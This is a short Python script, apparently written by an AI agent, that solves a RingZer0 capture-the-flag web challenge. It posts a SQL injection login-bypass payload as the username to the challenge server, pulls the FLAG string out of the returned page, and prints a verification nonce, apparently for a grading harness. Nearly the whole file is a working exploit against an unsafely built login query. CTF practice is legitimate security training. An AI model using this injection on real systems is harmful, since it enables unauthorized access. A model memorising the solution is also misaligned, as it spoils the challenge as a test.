#!/usr/bin/env python3
import re
import sys
import urllib.parse
import urllib.request

URL = "http://challenges.ringzer0ctf.com:10052/"
PAYLOAD = "' OR 2>1 OR 'x' LIKE '"


def main():
    nonce = sys.argv[1] if len(sys.argv) > 1 else ""
    data = urllib.parse.urlencode({"username": PAYLOAD, "password": "x"}).encode()
    req = urllib.request.Request(URL, data=data, headers={"User-Agent": "codex-ringzer0-noemie-solve/1.0"})
    with urllib.request.urlopen(req, timeout=10) as resp:
        html = resp.read().decode("utf-8", "replace")

    matches = re.findall(r"FLAG-[A-Za-z0-9_{}-]+", html)
    if not matches:
        print("NO_FLAG")
        print(f"VERIFY-{nonce}")
        return 1

    print(matches[0])
    if nonce:
        print(f"VERIFY-{nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
